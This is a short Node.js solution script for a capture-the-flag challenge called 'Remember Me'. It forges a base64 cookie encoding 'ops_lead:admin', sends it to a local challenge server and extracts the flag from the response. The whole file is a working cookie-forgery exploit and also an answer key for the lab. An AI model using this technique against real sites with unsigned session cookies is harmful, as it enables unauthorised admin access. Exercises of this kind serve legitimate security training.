#!/usr/bin/env node
// Challenge 11 - Remember Me: forge base64 cookie "ops_lead:admin" to reveal flag 11.
// Usage: node solutions/11-remember-me.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const token = Buffer.from('ops_lead:admin', 'utf8').toString('base64');
  const res = await fetch(`${BASE}/challenges/11`, {
    headers: { Cookie: `remember_11=${token}` },
  });
  if (!res.ok) throw new Error(`request failed with HTTP ${res.status}`);

  const html = await res.text();
  const flag = html.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found in response');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
